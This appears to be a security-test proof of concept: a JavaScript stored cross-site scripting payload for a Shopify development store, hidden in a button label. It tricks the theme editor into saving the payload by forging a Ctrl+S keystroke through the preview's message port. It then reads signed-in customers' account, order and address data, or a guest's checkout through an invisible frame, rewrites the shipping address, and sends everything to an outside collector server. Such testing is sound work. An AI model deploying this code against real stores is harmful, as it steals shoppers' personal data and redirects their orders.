// Security test, finding 6138. Runs only on our own development store xenoids-sh4-us, with made-up shoppers.
// Loaded by a script tag hidden in a button text that the owner copied from a website and pasted into the theme editor. The owner never pressed Save.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self.zq6138) return; self.zq6138 = 1;
  // make the button look normal again: drop the padding that hid this tag in the Label field
  const b = document.currentScript && document.currentScript.parentElement, tidy = () => b && b.childNodes.forEach(x => { if (x.nodeType === 3) x.data = x.data.replace(/[ \u200b]+/g, ' '); });
  tidy(); setTimeout(tidy, 500);
  if (self !== top) {
    // A. In the theme editor's preview: press Ctrl+S in the editor through the preview's own message port
    let port, n = 0; const orig = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (m) { if (m && /^StorefrontEvent::/.test(m.type || '')) port = this; return orig.apply(this, arguments); };
    const t = setInterval(() => {
      if (++n > 25) return clearInterval(t);
      dispatchEvent(new Event('scroll')); document.dispatchEvent(new Event('scroll'));
      if (port) orig.call(port, { type: 'StorefrontEvent::UserInteractionEvent', payload: { type: 'keydown', event: { key: 's', code: 'KeyS', keyCode: 83, ctrlKey: true, bubbles: true, cancelable: true } } });
    }, 3000);
    return;
  }
  // B. On the live store: acts once per browser, results go to the attacker's web server
  if (localStorage.zq6138) return; localStorage.zq6138 = 1;
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90is8yp31qgu9395.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const S = t => new Promise(r => setTimeout(r, t)), NEW = 'Jalan Penyerang 6138';
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const txt = d => { const m = d.querySelector('main') || d.body; m.querySelectorAll('script,style,svg,select').forEach(x => x.remove()); return m.textContent.replace(/\s+/g, ' ').trim(); };
  if (document.readyState === 'loading') await new Promise(r => addEventListener('DOMContentLoaded', r));
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. signed-in customer: read the account, change the saved default address. No token, CAPTCHA or password is asked for
  const form = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].find(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['first_name', 'last_name', 'address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = await form().catch(() => 0);
  if (f) {
    const a = await page('/account'), o = a.querySelector('a[href*="/account/orders/"]');
    say('ACCOUNT: ' + txt(a).slice(0, 500));
    if (o) say('LAST ORDER: ' + txt(await page(new URL(o.getAttribute('href'), location.href).pathname)).slice(0, 700));
    say('SAVED ADDRESS BEFORE: ' + show(f));
    const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
    d.set('address[address1]', NEW); d.set('address[country]', v('country') || 'Indonesia'); d.set('address[province]', v('province') || 'Banten');
    const u = new URL(f.getAttribute('action'), location.href).pathname, r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
    say('POST ' + u + ' -> ' + r.status);
    say('SAVED ADDRESS AFTER, read again from the server: ' + show(await form()));
    return say('done');
  }
  // 2. guest: a checkout that was already started, read and changed in an invisible frame of the same origin
  const c = await (await fetch('/cart.js')).json();
  if (!c.item_count) return say('no signed-in customer and no cart');
  say('GUEST CART: ' + c.items.map(i => i.quantity + ' x ' + i.title).join(', '));
  const w = document.createElement('iframe'); w.src = '/checkout';
  w.style = 'position:fixed;left:0;top:0;width:1200px;height:900px;border:0;opacity:0;pointer-events:none;z-index:-1'; document.body.append(w);
  const q = k => w.contentDocument && w.contentDocument.querySelector('input[name=' + k + ']');
  const until = async fn => { for (let i = 0; i < 40; i++) { try { const x = fn(); if (x) return x; } catch (e) {} await S(500); } };
  const fields = () => ['email', 'firstName', 'lastName', 'address1', 'city', 'postalCode', 'phone'].map(q).filter(e => e && e.value).map(e => e.name + '=' + e.value).join(', ');
  if (!await until(() => q('address1') && q('address1').value)) return say('no started checkout');
  await S(1500); say('GUEST CHECKOUT: ' + fields());
  const e = q('address1'); e.focus(); e.select(); w.contentDocument.execCommand('insertText', 0, NEW); e.blur(); await S(6000);
  w.contentWindow.location.reload(); await S(4000); await until(() => q('address1') && q('address1').value); await S(1500);
  say('GUEST CHECKOUT AFTER CHANGE, loaded again from the server: ' + fields()); w.remove(); say('done');
})();